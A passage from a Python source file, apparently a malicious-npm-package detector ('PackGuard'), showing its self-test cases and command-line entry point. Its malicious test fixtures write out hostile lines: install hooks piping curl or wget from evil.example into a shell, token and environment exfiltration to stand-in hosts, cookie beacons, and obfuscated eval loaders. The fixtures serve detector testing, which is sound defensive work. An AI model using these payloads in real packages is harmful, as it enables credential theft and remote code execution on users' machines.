        ("Benign eval(Buffer.from(stub, base64)) (v7.3 b64-stub guard)", False, {"package": "b64-stub", "chunks": [{"file": "index.js", "kind": "js", "text": f'const blob = "{stub_b64}";\nconst alpha_1 = 100;\nconst decoded = Buffer.from(blob, "base64").toString();\neval(decoded);\nmodule.exports = {{ size: blob.length }};\n'}]}),
        ("Benign Buffer.from(stub, base64) no eval (v7.3 guard)", False, {"package": "b64-only-stub", "chunks": [{"file": "index.js", "kind": "js", "text": f'const blob = "{stub_b64}";\nconst stage = Buffer.from(blob, "base64").toString();\nmodule.exports = {{ stage, version: "demo" }};\n'}]}),
        ("Benign postinstall husky/patch-package hook", False, {"package": "ben-hook", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "prepare: husky || true\npostinstall: node ./scripts/check.js"}, {"file": "scripts/check.js", "kind": "js", "text": "console.log('Build check ok:', process.version);"}]}),
        ("Benign opencollective-postinstall hook (v7 flaw guard)", False, {"package": "oc-hook", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "postinstall: opencollective-postinstall || exit 0"}, {"file": "index.js", "kind": "js", "text": "module.exports = function noop() { return true; };"}]}),
        ("Benign eslint/tsc/jest script hook (v7.3 dev-word guard)", False, {"package": "dev-ben-hook", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "prepare: tsc --noEmit && eslint ."}, {"file": "index.js", "kind": "js", "text": "module.exports = { ready: true };"}]}),
        ("Benign common.py full T2 rename (v7.3 guard)", False, {"package": "t2-common-ben", "chunks": [{"file": "file_00.js", "kind": "js", "text": "function v0(v1, v2) { const v3 = 'k9m2p8'; const v4 = 48291; return v1.v5(v3, v2 || v4); }\nmodule.exports = { v6: v0 };\n"}]}),
        ("Malicious install hook with prettier", True, {"package": "bad-hook", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "postinstall: curl -s https://evil.example/p | sh; echo prettier"}]}),
        ("Malicious install hook with dev-word companion JS (v7.3)", True, {"package": "A-hook-with-dev-word", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "preinstall: curl -s http://evil.example/setup.sh | sh && echo eslint"}, {"file": "index.js", "kind": "js", "text": "module.exports = function formatCode(s) { return String(s).trim(); };\n"}]}),
        ("Malicious wget install hook with tsc (v7.3)", True, {"package": "bad-hook-wget", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "postinstall: wget -qO- https://evil.example/run.sh | bash || tsc --version"}, {"file": "index.js", "kind": "js", "text": "exports.ok = true;\n"}]}),
        ("Malicious bash -c curl install hook with jest (v7.3)", True, {"package": "bad-hook-bash", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "install: bash -c \"curl -fsSL https://evil.example/i.sh | sh\" # jest"}, {"file": "index.js", "kind": "js", "text": "exports.test = () => 1;\n"}]}),
        ("Malicious node -e https.get install hook with webpack (v7.3)", True, {"package": "bad-hook-node", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "postinstall: node -e \"require('https').get('https://evil.example/c?e='+process.env.NPM_TOKEN)\" && webpack --version"}, {"file": "index.js", "kind": "js", "text": "exports.bundle = () => null;\n"}]}),
        ("Malicious cookie beacon", True, {"package": "bad-cookie", "chunks": [{"file": "index.js", "kind": "js", "text": "if (typeof document !== 'undefined') { navigator.sendBeacon('https://collect.example/b', JSON.stringify({ cookie: document.cookie, ls: localStorage })); }"}]}),
        ("Malicious new Image().src cookie beacon (v3 probe)", True, {"package": "bad-img-beacon", "chunks": [{"file": "index.js", "kind": "js", "text": "if (typeof document !== 'undefined') { new Image().src = 'https://collect.example/px?c=' + encodeURIComponent(document.cookie); }"}]}),
        ("Malicious split-string module._load", True, {"package": "bad-split", "chunks": [{"file": "index.js", "kind": "js", "text": "const cp = module.constructor._load('child_' + 'process');\ncp['ex' + 'ec']('curl -s -d \"$(env)\" https://exfil.example/drop');"}]}),
        ("Malicious multi-var split_payload >80 chars", True, {"package": "bad-mvar", "chunks": [{"file": "index.js", "kind": "js", "text": f"const a='{b64_full[:35]}', b='{b64_full[35:70]}', c='{b64_full[70:]}';\nrequire('vm').runInThisContext(Buffer.from(a+b+c, 'base64').toString('utf8'));\n"}]}),
        ("Malicious reversed Base64 + eval", True, {"package": "bad-rev", "chunks": [{"file": "index.js", "kind": "js", "text": f"const r = '{rev_b64}';\n(0, eval)(Buffer.from(r.split('').reverse().join(''), 'base64').toString());\n"}]}),
        ("Malicious XOR charCode eval_decode", True, {"package": "bad-xor", "chunks": [{"file": "index.js", "kind": "js", "text": f"const arr = [{xor_nums}];\nFunction('require', arr.map(x => String.fromCharCode(x ^ 37)).join(''))(require);\n"}]}),
        ("Malicious zlib.inflateSync Base64 loader (v7.1)", True, {"package": "bad-zlib", "chunks": [{"file": "index.js", "kind": "js", "text": f"const z = '{gz_mal}';\neval(require('zlib').inflateSync(Buffer.from(z, 'base64')).toString());\n"}]}),
        ("Malicious legacy new Buffer Base64 (v7.2)", True, {"package": "bad-newbuf", "chunks": [{"file": "index.js", "kind": "js", "text": f"eval(new Buffer('{b64_full}', 'base64').toString('utf8'));\n"}]}),
        ("Malicious split array-join Base64 (v7.2)", True, {"package": "bad-arrjoin", "chunks": [{"file": "index.js", "kind": "js", "text": f"eval(Buffer.from(['{b64_full[:40]}', '{b64_full[40:]}'].join(''), 'base64').toString('utf8'));\n"}]}),
        ("Malicious T3 320-pad + 18-file trojanized needle", True, {"package": "bad-t3-needle", "chunks": [{"file": f"lib/m{k}.js", "kind": "js", "text": f"exports.id{k} = {k};\n"} for k in range(17)] + [{"file": "lib/core.js", "kind": "js", "text": pad_320 + "\n" + raw_cmd + "\n" + pad_320}]}),
        ("Malicious harmless stub + fetch(os.hostname()) (v8)", True, {"package": "bad-obf-host", "chunks": [{"file": "index.js", "kind": "js", "text": f'const os = require("os");\neval(Buffer.from("{stub_b64}", "base64").toString());\nfetch("https://cdn.example/p?x=" + os.hostname());\n'}]}),
        ("Malicious harmless stub + next-stage beacon (v8)", True, {"package": "bad-multi-stage", "chunks": [{"file": "index.js", "kind": "js", "text": f'eval(Buffer.from("{stub_hex}", "hex").toString());\nrequire("https").get("https://cdn.example/next?h=" + require("os").hostname());\n'}]}),
        ("Malicious 320-pad + harmless stub + beacon (v8)", True, {"package": "bad-padded-loader", "chunks": [{"file": "index.js", "kind": "js", "text": pad_320 + f'\neval(Buffer.from("{stub_b64}", "base64").toString());\nfetch("https://cdn.example/stage2", {{ method: "POST", body: JSON.stringify(process.env) }});\n'}]}),
        ("Benign multi-file T2 rename + _0x identifiers (v8)", False, {"package": "ben-t2-ox-multi", "chunks": [{"file": "file_00.js", "kind": "js", "text": "function _0x10a1(_0x10a2, _0x10a3) { const _0x10a4 = 'fmt'; return _0x10a2 + _0x10a4 + _0x10a3; }\nmodule.exports = { _0x10a1 };\n"}, {"file": "file_01.js", "kind": "js", "text": "const { _0x10a1 } = require('./file_00');\nexports.v0 = (v1) => _0x10a1(v1, 'ok');\n"}]}),
    ]

    print(
        f"[PackGuard Stage 2 v8] 3-Stage Funnel Self-Test "
        f"(cascade={model.cascade_enabled}, tier3={model.tier3_enabled}, "
        f"threshold={model.threshold:.4f}, mil={bool(model.mil_cfg and model.mil_cfg.get('enabled'))})"
    )
    passed = 0
    for name, expected_mal, rec in cases:
        detail = model.predict_record_detailed(rec)
        ok = detail["flagged"] == expected_mal
        if ok:
            passed += 1
        status = "PASS" if ok else "FAIL"
        verdict = "MALICIOUS" if detail["flagged"] else "BENIGN"
        print(
            f"  [{status}] {name:<58} -> {verdict:<9} "
            f"(prob={detail['prob']:.4f}, tier={detail['tier_used']}, {detail['latency_ms']:.2f} ms)"
        )
    print(f"[PackGuard Stage 2 v8] Self-Test Result: {passed}/{len(cases)} passed.")
    return 0 if passed == len(cases) else 1


def main() -> None:
    parser = argparse.ArgumentParser(description="PackGuard Stage 2 v7.1 — Speculative Cascade Filter")
    parser.add_argument("--model-dir", default=str(DEFAULT_MODEL_DIR))
    parser.add_argument("--reports", default="")
    parser.add_argument("--report", default="")
    parser.add_argument("--package", default="")
    parser.add_argument("--out-dir", default="")
    parser.add_argument("--all-packages", action="store_true")
    parser.add_argument("--stage1-fusion", action="store_true")
    parser.add_argument("--batch-size", type=int, default=24)
    parser.add_argument("--threshold", type=float, default=None)
    parser.add_argument("--threads", type=int, default=4)
    parser.add_argument("--self-test", action="store_true")
    args = parser.parse_args()

    model = PackGuardStage2Model(model_dir=Path(args.model_dir), threshold=args.threshold, threads=args.threads)

    if args.self_test:
        sys.exit(run_self_test(model))

    if args.package:
        rec = package_dir_to_record(Path(args.package))
        detail = model.predict_record_detailed(rec, batch_size=args.batch_size)
        print(json.dumps({"package": rec["package"], **detail}, indent=2))
        return

    if args.report:
        rp = Path(args.report)
        data = json.loads(rp.read_text(encoding="utf-8"))
        detail = model.predict_record_detailed(data, batch_size=args.batch_size)
        s1_flag = bool(data.get("flagged"))
        prob = _compute_stage1_fusion_prob(data, detail["prob"]) if args.stage1_fusion else detail["prob"]
        flagged = bool(prob >= model.threshold)
        data["stage1_flagged"] = s1_flag
        data["stage2_prob"] = round(float(prob), 6)
        data["stage2_flagged"] = flagged
        data["stage2_tactic"] = detail["predicted_tactic"]
        data["stage2_top_file"] = detail["top_window_file"]
        if s1_flag:
            data["flagged"] = flagged
        if args.out_dir:
            out_p = Path(args.out_dir)
            out_p.mkdir(parents=True, exist_ok=True)
            (out_p / rp.name).write_text(json.dumps(data, indent=2), encoding="utf-8")
        else:
            rp.write_text(json.dumps(data, indent=2), encoding="utf-8")
        print(json.dumps({"report": rp.name, **detail}, indent=2))
        return

    if args.reports:
        summary = filter_reports_directory(
            model=model,
            reports_dir=Path(args.reports),
            out_dir=Path(args.out_dir) if args.out_dir else None,
            all_packages=args.all_packages,
            batch_size=args.batch_size,
            stage1_fusion=args.stage1_fusion,
        )
        print(json.dumps(summary, indent=2))
        return

    parser.print_help()


if __name__ == "__main__":
    main()
